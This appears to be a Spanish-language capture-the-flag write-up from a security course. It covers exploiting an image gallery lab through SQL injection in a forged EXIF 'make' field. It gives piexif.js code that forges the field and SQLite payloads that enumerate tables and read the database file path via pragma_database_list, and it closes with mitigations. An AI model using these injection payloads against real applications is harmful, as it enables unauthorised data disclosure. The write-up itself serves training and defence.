![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-IX%20SQLi-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-Lab%20Galer%C3%ADa%20de%20im%C3%A1genes-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-SQLi%20EXIF%20%2B%20pragma__database__list-critical)

# 🖼️ Laboratorio "Galería de imágenes" — SQLi EXIF + `pragma_database_list`

> ℹ️ **Nota:** Entrega del **Módulo IX (SQL Injection)** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar). Challenge-id `20`. Estado: **Resuelto / Completado**.

---

## 🧠 Enunciado

> Una galería permite **subir imágenes**; para cada una muestra el **"Fabricante"**. Encontrá la flag.

---

## 🔍 Análisis — el flag NO está en una fila

La subida es **multipart**: `POST /` con el campo de archivo `img`. La vista muestra `"Fabricante:"` = EXIF **`make`** de la imagen → mismo vector SQLi que ["Mis viajes"](07-lab-mis-viajes.md): el `make` se concatena en el `INSERT`.

Pero al enumerar el esquema aparece **una sola tabla** y **sin flag**:

```
images(id, name, manufacturer)   -- name = nombre de archivo; ningún campo tiene el flag
```

El giro del lab: **el flag está en el NOMBRE DEL ARCHIVO de la propia base de datos SQLite**. Hay que leer la ruta del fichero `.db`, no una columna.

---

## 💥 Explotación

**1) Inyección vía EXIF `make`** (idéntica técnica que "Mis viajes": `canvas` JPEG base + **piexif.js** para forjar el EXIF + concat SQLite `||`):

```js
const exif = piexif.dump({ "0th": { [piexif.ImageIFD.Make]: PAYLOAD } });
const jpg  = piexif.insert(exif, baseJpegDataURL);
// subir jpg como campo multipart "img" en POST /
```

**2) Leer la ruta del archivo de BD** con `pragma_database_list` (SQLite): la columna `file` de la base `main` es la ruta completa del `.db`:

```sql
PAYLOAD = '||(SELECT file FROM pragma_database_list WHERE name='main')||'
```

El `"Fabricante"` que muestra la galería pasa a ser la **ruta del archivo de base de datos**:

```
/app/DESAFIO-SUPERADO-<flag>.db
```

El nombre del archivo **contiene el flag** (32-hex).

> Para descubrir que no había flag en columnas se enumeró primero:
> `'||(SELECT group_concat(tbl_name) FROM sqlite_master WHERE type='table')||'`
> `'||(SELECT group_concat(name) FROM pragma_table_info('images'))||'`

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vector | **SQLi vía EXIF `make`** en `POST /` (multipart, campo `img`) |
| Técnica | piexif.js + concat SQLite `||` |
| Truco final | `SELECT file FROM pragma_database_list WHERE name='main'` → ruta del `.db` |
| Dónde está el flag | En el **nombre del archivo** de la BD: `/app/DESAFIO-SUPERADO-<flag>.db` |
| **Flag** | `‹32 hex — capturado en el solve; lab marcado Completado en la plataforma›` |

Juez: **válido** → laboratorio **Resuelto**. ✅

---

## 🔓 Vulnerabilidades

1. **SQL Injection** por metadato EXIF `make` controlable (CWE-89).
2. **Fuga de información del entorno**: `pragma_database_list` expone rutas del filesystem del servidor (y acá, el secreto embebido en el nombre del `.db`).

## 🛡️ Mitigación (.NET / buenas prácticas)

- **Parametrizar** el INSERT del metadato EXIF (ver también [07 "Mis viajes"](07-lab-mis-viajes.md)).
- **Sanitizar/descartar EXIF** de las imágenes subidas.
- **Mínimo privilegio** del usuario/engine de BD: deshabilitar funciones de introspección (`pragma_*`, `sqlite_master`) donde no se necesiten; en motores server (SQL Server/Postgres) restringir acceso a vistas de catálogo.
- **No poner secretos en nombres de archivo ni rutas** accesibles por la propia query.
- Defensa en profundidad: WAF + logging de patrones SQLi.

---

> 📌 **Nota de serie:** este lab y ["Mis viajes"](07-lab-mis-viajes.md) comparten el vector **SQLi por EXIF** (piexif + concat SQLite). La diferencia pedagógica es *dónde* vive el secreto: en "Mis viajes" es una **fila** de otro usuario; acá es el **nombre del archivo de la base**, que obliga a usar `pragma_database_list`.
